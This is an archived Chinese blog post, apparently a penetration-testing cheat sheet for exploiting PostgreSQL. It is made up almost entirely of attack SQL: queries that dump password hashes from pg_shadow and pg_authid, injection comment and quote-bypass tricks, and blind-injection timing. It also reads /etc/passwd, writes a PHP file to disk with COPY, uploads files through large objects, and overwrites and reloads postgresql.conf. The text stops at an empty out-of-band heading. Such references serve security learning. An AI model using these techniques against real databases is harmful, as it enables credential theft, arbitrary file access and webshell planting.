---
title: PostgreSQL利用
author: C1oudfL0w0
blog_name: 雲流のLowest World
blog_url: https://c1oudfl0w0.github.io/blog/
source_url: https://c1oudfl0w0.github.io/blog/2026/01/22/PostgreSQL%E5%88%A9%E7%94%A8
published_at: '2026-01-22'
archived_at: '2027-01-02'
category: 80-dev-ops
tags:
- Postgres
summary: 参考： <https://tttang.com/archive/1547> <https://blog.csdn.net/HatOfDragon/article/details/54601121> <https://www.cnblogs.com/yilishazi/p/14710349.html>
  列目录 列数据库...
license: 版权归原作者所有
content_hash: sha256:01727029b618e4abf49aac9fd7da754c2f0b10ef14d69a815d104e1ae28daf1c
---

> **原文标题**：PostgreSQL利用
> **作者 / 博客**：C1oudfL0w0（[雲流のLowest World](https://c1oudfl0w0.github.io/blog/)）
> **原文链接**：<https://c1oudfl0w0.github.io/blog/2026/01/22/PostgreSQL%E5%88%A9%E7%94%A8>
> **发布日期**：2026-01-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

参考：

<https://tttang.com/archive/1547>

<https://blog.csdn.net/HatOfDragon/article/details/54601121>

<https://www.cnblogs.com/yilishazi/p/14710349.html>

---

# 信息收集

```postgresql
-- 详细信息
select version();

-- 版本信息
show server_version;
select pg_read_file('PG_VERSION', 0, 200);

-- 数字版本信息包括小版号
SHOW server_version_num;
SELECT current_setting('server_version_num');
```

列目录

```postgresql
-- 注意: 在早期的 PostgreSQL 版本中,pg_ls_dir 不允许使用绝对路径
select pg_ls_dir('/etc');

-- 获取 pgsql 安装目录
select setting from pg_settings where name = 'data_directory';

-- 查找 pgsql 配置文件路径
select setting from pg_settings where name='config_file'
```

列数据库

```postgresql
SELECT datname FROM pg_database;
```

查看支持的语言

```postgresql
select * from pg_language;
```

查看安装的扩展

```postgresql
select * from pg_available_extensions;
```

查看服务器 ip 地址

```postgresql
select inet_server_addr()
```

---

# 账户操作

查看当前用户是不是管理员权限

```postgresql
SELECT current_setting('is_superuser');
-- on 代表是, off 代表不是

SHOW is_superuser;
SELECT usesuper FROM pg_user WHERE usename = CURRENT_USER;
```

查询密码

```postgresql
SELECT usename, passwd FROM pg_shadow;
SELECT rolname,rolpassword FROM pg_authid;

-- 当前加密方式，password_encryption参数决定了密码怎么被hash
SELECT name,setting,source,enumvals FROM pg_settings WHERE name = 'password_encryption';
```

---

# 注入

注释符 `--`，`/**/`（注意 postgres 的这个注释符需要成对）

## 关于转义

postgresql 9 之前，反斜杠转义

postgresql 9 之后，反斜杠已经变成了普通字符，如果需要使用反斜杠转义可以在需要转义的字符串前面加上E（E就是Escape）：

```postgresql
SELECT * FROM user WHERE username LIKE E'%\t%';
```

postgresql 中字符串需要用单引号包裹，如果使用双引号，系统将认为那是变量

所以最常见的转义就是对单引号的转义，postgresql 对单引号的转义有两种方式：

```postgresql
UPDATE user SET username = 'Peter''s Name' WHERE id = 1;
UPDATE user SET username = E'Peter\s Name' WHERE id = 1;
```

---

## 盲注

延时函数

```postgresql
select pg_sleep(5)
```

if 判断：

```postgresql
select case when (1>0) then 1 else 0 end
```

---

# 文件操作

读文件

```postgresql
-- 在早期的 PostgreSQL 版本中,pg_read_file 不允许使用绝对路径
select pg_read_file('/etc/passwd');

-- 单引号被转义的情况下使用
select/**/PG_READ_FILE($$/etc/passwd$$)

create table testf0x(t TEXT);
copy testf0x from '/etc/passwd';
select * from testf0x limit 1 offset 0;

Select lo_import('/etc/passwd',12345678);
select array_agg(b)::text::int from(select encode(data,'hex')b,pageno from pg_largeobject where loid=12345678 order by pageno)a

-- 单引号被转义的情况下使用
select/**/lo_import($$/etc/passwd$$,11111);
select/**/cast(encode(data,$$base64$$)as/**/integer)/**/from/**/pg_largeobject/**/where/**/loid=11111
```

写文件

```postgresql
COPY (select '<?php phpinfo();?>') to '/tmp/1.php';
COPY (select convert_from(decode('ZmZmZmZmZmYweA==','base64'),'utf-8')) to '/tmp/success.txt';

select lo_from_bytea(12349,'ffffffff0x');
SELECT lo_export(12349, '/tmp/ffffffff0x.txt');

-- 记下生成的lo_creat ID
select lo_creat(-1);

-- 替换 24577 为生成的lo_creat ID
INSERT INTO pg_largeobject(loid, pageno, data) values (24577, 0, decode('ZmZmZmZmZmYweA==', 'base64'));
select lo_export(24577, '/tmp/success.txt');
```

分页上传

```postgresql
SELECT lo_create(12345);
INSERT INTO pg_largeobject VALUES (12345, 0, decode('6666', 'hex'));
INSERT INTO pg_largeobject VALUES (12345, 1, decode('666666', 'hex'));
INSERT INTO pg_largeobject VALUES (12345, 2, decode('6666', 'hex'));
INSERT INTO pg_largeobject VALUES (12345, 3, decode('663078', 'hex'));
SELECT lo_export(12345, '/tmp/ffffffff0x.txt');
SELECT lo_unlink(12345);
```

```postgresql
select lo_create(11116);
select lo_put(11116,0,'dGVzdDEyM');
select lo_put(11116,9,'zQ1Ng==');

select lo_from_bytea(11141,decode(encode(lo_get(11116),'escape'),'base64'));
select lo_export(11141,'/tmp/test.txt');
SELECT lo_unlink(11141);

-- 查看创建的 lo_creat ID
select * from pg_largeobject

-- 使用 lo_unlink 进行删除
SELECT lo_unlink(12345);
```

创建文件夹

```postgresql
select setting from pg_settings where name='config_file'	-- 查看配置文件路径
select pg_read_file('/var/lib/postgresql/data/postgresql.conf');

-- 修改并覆盖配置文件
log_destination = 'csvlog'
log_directory = '/tmp/f0x'
log_filename = 'postgresql-%Y-%m-%d_%H%M%S.log'
log_rotation_size = 100MB
log_rotation_age = 1d
log_min_messages = INFO
logging_collector = on

-- 将修改后的配置文件加载到largeobject中
select lo_from_bytea(10001,decode('base64的配置文件内容','base64'));
-- 通过lo_export覆盖配置文件
select lo_export(10001,'/var/lib/postgresql/data/postgresql.conf');
SELECT lo_unlink(10001);

-- 重新加载配置文件
select pg_reload_conf();

-- 查询一下修改是否成功
select name,setting,short_desc from pg_settings where name like 'log_%';
```

---

# 带外数据
